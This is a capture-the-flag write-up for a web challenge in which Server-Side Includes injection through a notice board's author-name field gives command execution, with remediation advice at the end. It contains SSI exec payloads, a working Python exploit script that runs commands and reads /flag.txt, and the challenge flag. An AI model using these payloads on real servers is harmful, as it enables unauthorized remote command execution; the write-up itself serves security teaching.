---
title: "Hack The Holidays CTF 2026: Tockerry (Web, SSI Injection)"
description: "An .shtml page that executes directives slipped into the author name."
date: 2026-12-28 19:50:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, ssi, command-injection, rce]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Server-Side Includes injection (RCE) |
| **Difficulty** | Easy |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{7c9339a0ac95a03c4ebd999816dd59af}` |
| **Solved By** | **0xR3v3ng3r** |

---

### Server-Side Includes injection leading to command execution

**Overview.** Tockerry is a community centre's public notice board: residents post small ads (title, message, name). When a site serves pages with the `.shtml` extension, a major hint appears: Server-Side Includes (SSI) are probably enabled. SSI are small HTML directives interpreted by the server, and if user input is injected into them, we get command execution.

**Reconnaissance.** We post a notice via `POST /post.php` (fields `title`, `message`, `name`). The notice page is served as `.shtml` (e.g. `/notices/n-xxxx.shtml`) and shows "Posted by `<name>`". So the `name` field is reinserted into an SSI page.

![.shtml pages and the name field](/assets/img/posts/hack-the-holidays-2026/tockerry/fig1_recon.png){: .shadow .rounded-10 }

The `.shtml` extension is the signal: the server (Apache `mod_include` or equivalent) parses the page for SSI directives before sending it. If `name` is not filtered, we can slip a directive in.

**The vulnerability: SSI injection.** SSI directives look like special HTML comments:

```
<!--#echo var="DATE_LOCAL" -->
<!--#include file="..." -->
<!--#exec cmd="..." -->     <-- runs a shell command
```

So we submit as the name:

```
<!--#exec cmd="id" -->
```

The notice page then shows, in place of the name, the result of the `id` command: server-side execution confirmed. This is an SSI injection (CWE-97: Server-Side Includes Injection), equivalent to remote command execution.

**Exploitation: read the flag.** We just replace the command with the flag read:

```
name = <!--#exec cmd="cat /flag.txt" -->
```

The "Posted by ..." byline then shows the content of `/flag.txt`.

![SSI injection -> flag](/assets/img/posts/hack-the-holidays-2026/tockerry/fig2_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{7c9339a0ac95a03c4ebd999816dd59af}`

### Final exploit (A to Z)

`exploit.py` posts a notice whose `name` field contains `<!--#exec cmd="..." -->`, follows the redirect to the `.shtml` page, then reads the output in the "Posted by" byline. It proves execution (`id`) then reads `/flag.txt`.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Tockerry" (Hack The Holiday's 2026, EASY)
------------------------------------------------------------------
Panneau d'affichage de village. Les annonces sont rendues dans des pages
.shtml (Server-Side Includes actives). Le champ `name` ("Posted by ...") est
inclus dans la page SANS filtrage -> INJECTION SSI : une directive
<!--#exec cmd="..." --> est executee par le serveur. On lit /flag.txt via
<!--#exec cmd="cat /flag.txt" -->, dont la sortie remplace "Posted by".

Usage : python exploit.py https://<instance>...
"""
import sys, re, html, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"

def run(cmd, title="probe"):
    name = f'<!--#exec cmd="{cmd}" -->'
    r = requests.post(BASE + "/post.php",
                      data={"title": title, "message": "x", "name": name},
                      allow_redirects=False, timeout=30)
    loc = r.headers.get("Location")
    if not loc:
        return f"(pas de redirection : {r.status_code})"
    page = requests.get(BASE + loc, timeout=30).text
    i = page.find("Posted by ")
    if i < 0:
        return "(byline introuvable)"
    out = page[i + len("Posted by "):page.find("</p>", i)]
    return html.unescape(out).strip()

def main():
    print("[*] id   :", run("id"))
    print("[*] ls /  :", run("ls -la /")[:200])
    out = run("cat /flag.txt")
    m = re.search(r"WEBVERSE\{[^}]+\}", out)
    print("\n[+] FLAG :", m.group(0) if m else out)

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** Notices are rendered in `.shtml` pages where Server-Side Includes are active. A notice's `name` field is reinserted into the SSI page without filtering and shown in "Posted by ...". So we submit a name containing the directive `<!--#exec cmd="id" -->`, which the server runs before sending the page: the byline shows the command output. We then replace `id` with `cat /flag.txt` and the flag appears in the byline.

**The logic behind the challenge.** This is an SSI injection (CWE-97), a cousin of template and command injection. The root cause is twofold: SSI are enabled and allow the dangerous `#exec` directive (command execution), and user input (`name`) is inserted into a page parsed by the SSI engine without escaping. The server then no longer distinguishes the notice's "data" from the "directives" it should execute, exactly the same conceptual flaw as SQLi (data vs code). A `.shtml` extension and a reflected field are enough to turn a harmless notice board into command execution.

**How to fix it.** The safest fix is to not use SSI to display user content: render pages with a template that systematically escapes inputs. If SSI must stay, disable `#exec` (Apache directive `Options +IncludesNOEXEC` instead of `+Includes`), which forbids command execution, and escape any directive character (`<`, `>`, and the `<!--#` sequence) in reflected fields. More broadly: validate inputs, serve user content from non-interpreted files (static `.html`, not `.shtml`), run the server with minimal privileges, and do not leave the flag readable by the web process. In short: separate data from directives, and cut the include engine's ability to execute commands.

---

*Challenge solved by **0xR3v3ng3r***
